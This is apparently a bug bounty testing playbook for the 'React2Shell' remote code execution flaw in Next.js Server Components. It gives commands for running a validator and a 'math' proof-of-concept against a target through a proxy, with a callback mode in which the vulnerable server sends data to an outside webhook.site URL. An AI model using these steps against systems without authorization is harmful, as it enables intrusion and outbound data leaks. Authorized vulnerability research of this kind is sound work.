# React2Shell PoC Testing Playbook

## Quick Start

### 1. Set proxy once

```bash
export PROXY="http://username:password@p.webshare.io:80"
```

The scripts will automatically use this `PROXY` environment variable for all requests.

### 2. Run validation (uses $PROXY automatically)

```bash
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
```

This performs safe, read-only validation to confirm the vulnerability exists. It checks for:
- RSC endpoints (`/_next/rsc`, `/api/__nextjs_action`)
- Flight protocol indicators
- WAF protection
- Provides confidence level (high/medium/none)

### 3. Run math POC for code execution proof

```bash
python3 math_poc.py -u https://target.com -o math_evidence.json
```

This demonstrates actual code execution by performing a harmless mathematical calculation on the server. The response will contain the calculation result, proving code execution occurred.

### 4. With callback (MOST CONVINCING)

```bash
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json
```

**Why this is most convincing:**
- The server executes the calculation AND sends the result to your callback URL
- You get proof in two places: the HTTP response AND the callback request
- Screenshot the webhook.site page showing the incoming request as evidence

**To get a callback URL:**
1. Visit https://webhook.site
2. Copy your unique URL (e.g., `https://webhook.site/abc123def456`)
3. Use it in the `--callback` parameter

---

## What You Need to Know

### Evidence Files

Both scripts save JSON evidence files with:
- Timestamps (ISO format)
- IP addresses (public and local)
- Request/response details
- Vulnerability indicators
- All metadata needed for bug bounty reports

### Automatic Metadata

All requests automatically include:
- `X-Bug-Bounty-Handle: apskis` - Your handle in server logs
- `X-Timestamp: [ISO timestamp]` - For log correlation
- `X-Public-IP: [your IP]` - For request identification

This makes it easy for the target to identify your legitimate security research in their logs.

### Important Notes

✅ **Safe Testing:**
- Only harmless mathematical calculations are performed
- No data exfiltration
- No system modifications
- All testing is read-only validation or harmless proof-of-concept

❌ **Never:**
- Execute arbitrary commands
- Exfiltrate real data
- Create backdoors
- Cause service disruption

### If Proxy Not Working

If you need to specify proxy per-command instead of using the environment variable:

```bash
python3 safe_poc_validator.py -u https://target.com --proxy "http://user:pass@p.webshare.io:80" -o validation_evidence.json

python3 math_poc.py -u https://target.com --proxy "http://user:pass@p.webshare.io:80" --callback https://webhook.site/YOUR-ID -o math_evidence.json
```

---

## Recommended Workflow

1. **Set proxy once** (see step 1 above)
2. **Run validation** to confirm vulnerability exists
3. **Get webhook URL** from webhook.site
4. **Run math POC with callback** for maximum proof
5. **Screenshot webhook.site** showing the callback request
6. **Submit evidence files** (JSON outputs + screenshot) in your bug bounty report

---

## Troubleshooting

**Scripts not finding proxy?**
- Make sure you exported it: `export PROXY="..."`
- Check it's set: `echo $PROXY`
- Or use `--proxy` flag directly

**No callback received?**
- Check webhook.site URL is correct
- Verify target endpoint is actually vulnerable
- Check if WAF is blocking outbound requests

**Validation shows "not vulnerable"?**
- Target may have been patched
- WAF may be blocking detection
- Endpoint may not be using React Server Components
